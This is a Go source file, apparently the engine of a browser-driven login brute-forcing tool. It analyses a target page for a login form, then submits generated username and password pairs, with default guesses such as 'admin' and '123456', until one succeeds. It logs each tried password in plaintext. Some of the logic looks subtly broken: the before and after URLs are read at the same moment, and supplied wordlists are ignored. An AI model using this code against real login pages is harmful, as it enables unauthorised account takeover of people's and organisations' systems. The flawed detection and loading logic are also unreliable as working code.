package engine

import (
	"context"
	"time"

	"go.uber.org/zap"
	"webbrute/backend/core/analyzer"
	"webbrute/backend/core/browser"
	"webbrute/backend/core/detector"
	"webbrute/backend/models"
	"webbrute/backend/utils"
)

type BruteEngine struct {
	browser *browser.BrowserEngine
}

func NewBruteEngine() *BruteEngine {
	return &BruteEngine{}
}

func (e *BruteEngine) SetBrowser(browser *browser.BrowserEngine) {
	e.browser = browser
}

func (e *BruteEngine) AnalyzeTarget(ctx context.Context, url string) (*analyzer.PageInfo, error) {
	browserCtx, err := e.browser.NewContext(ctx)
	if err != nil {
		return nil, err
	}
	defer browserCtx.Close()

	if err := browserCtx.Navigate(ctx, url); err != nil {
		return nil, err
	}

	browserCtx.WaitTimeout(2 * time.Second)

	html, err := browserCtx.HTML(ctx)
	if err != nil {
		return nil, err
	}

	title, _ := browserCtx.GetTitle()
	pageInfo := analyzer.AnalyzeHTML(url, title, html)

	utils.Info("Target analyzed",
		zap.String("url", url),
		zap.Bool("is_login", pageInfo.IsLogin),
		zap.String("auth_type", string(pageInfo.AuthType)))

	return pageInfo, nil
}

func (e *BruteEngine) ExecuteBrute(ctx context.Context, task *models.BruteTask, options *models.TaskOptions) (*ProgressTracker, error) {
	browserCtx, err := e.browser.NewContext(ctx)
	if err != nil {
		return nil, err
	}
	defer browserCtx.Close()

	if err := browserCtx.Navigate(ctx, task.TargetURL); err != nil {
		return nil, err
	}

	browserCtx.WaitTimeout(2 * time.Second)

	html, err := browserCtx.HTML(ctx)
	if err != nil {
		return nil, err
	}

	title, _ := browserCtx.GetTitle()
	pageInfo := analyzer.AnalyzeHTML(task.TargetURL, title, html)

	if !pageInfo.IsLogin {
		utils.Warn("Target does not appear to be a login page", zap.String("url", task.TargetURL))
	}

	generator := NewSequenceGenerator(models.BruteMode(task.Mode), nil, nil)
	if task.Username != "" {
		generator.SetFixedUsername(task.Username)
	}
	if task.Password != "" {
		generator.SetFixedPassword(task.Password)
	}

	usernames, passwords := e.loadDictionaries(task)
	generator.usernames = usernames
	generator.passwords = passwords

	sequences := generator.Generate()
	tracker := NewProgressTracker(len(sequences))
	taskCtx := NewTaskContext()

	go func() {
		for i, seq := range sequences {
			taskCtx.WaitIfPaused()
			if taskCtx.IsStopped() {
				return
			}

			select {
			case <-taskCtx.Done():
				return
			default:
			}

			result := e.tryLogin(browserCtx, pageInfo, seq.Username, seq.Password)
			tracker.Increment(seq.Username, seq.Password, result.Status, result.Reason)

			utils.Info("Attempt completed",
				zap.Int("progress", i+1),
				zap.Int("total", len(sequences)),
				zap.String("username", seq.Username),
				zap.String("password", seq.Password),
				zap.String("status", result.Status))

			if result.IsSuccess() && options.StopOnSuccess {
				taskCtx.Stop()
			}

			time.Sleep(time.Duration(options.Interval) * time.Second)
		}
		taskCtx.Stop()
	}()

	go func() {
		for {
			select {
			case <-taskCtx.Done():
				return
			default:
				idx, success, failed, progress := tracker.Progress()
				task.CurrentIdx = idx
				task.SuccessCount = success
				task.FailedCount = failed
				task.Progress = progress
				time.Sleep(500 * time.Millisecond)
			}
		}
	}()

	<-taskCtx.Done()

	return tracker, nil
}

func (e *BruteEngine) tryLogin(browserCtx browser.BrowserContext, pageInfo *analyzer.PageInfo, username, password string) *models.Result {
	if len(pageInfo.Forms) == 0 {
		return &models.Result{
			Status: string(models.ResultStatusError),
			Reason: "No login form found",
		}
	}

	form := pageInfo.Forms[0]

	if err := browserCtx.SendKeys(form.UsernameField.Selector, username); err != nil {
		return &models.Result{
			Status: string(models.ResultStatusError),
			Reason: "Failed to fill username",
		}
	}

	if err := browserCtx.SendKeys(form.PasswordField.Selector, password); err != nil {
		return &models.Result{
			Status: string(models.ResultStatusError),
			Reason: "Failed to fill password",
		}
	}

	time.Sleep(100 * time.Millisecond)

	if err := browserCtx.Click(form.SubmitButton.Selector); err != nil {
		return &models.Result{
			Status: string(models.ResultStatusError),
			Reason: "Failed to click submit button",
		}
	}

	browserCtx.WaitTimeout(3 * time.Second)

	afterHTML, _ := browserCtx.HTML(context.Background())
	beforeURL := browserCtx.GetURL()
	afterURL := browserCtx.GetURL()
	detectResult := detector.DetectLoginResult(beforeURL, afterURL, afterHTML)

	if detectResult.Success {
		return &models.Result{
			Status: string(models.ResultStatusSuccess),
			Reason: detectResult.Reason,
		}
	}

	return &models.Result{
		Status: string(models.ResultStatusFailed),
		Reason: detectResult.Reason,
	}
}

func (e *BruteEngine) loadDictionaries(task *models.BruteTask) ([]string, []string) {
	usernames := []string{}
	passwords := []string{}

	if len(usernames) == 0 {
		usernames = append(usernames, "admin", "root", "user", "test")
	}
	if len(passwords) == 0 {
		passwords = append(passwords, "admin", "123456", "password", "12345678")
	}

	return usernames, passwords
}

func (e *BruteEngine) Close() error {
	return e.browser.Close()
}
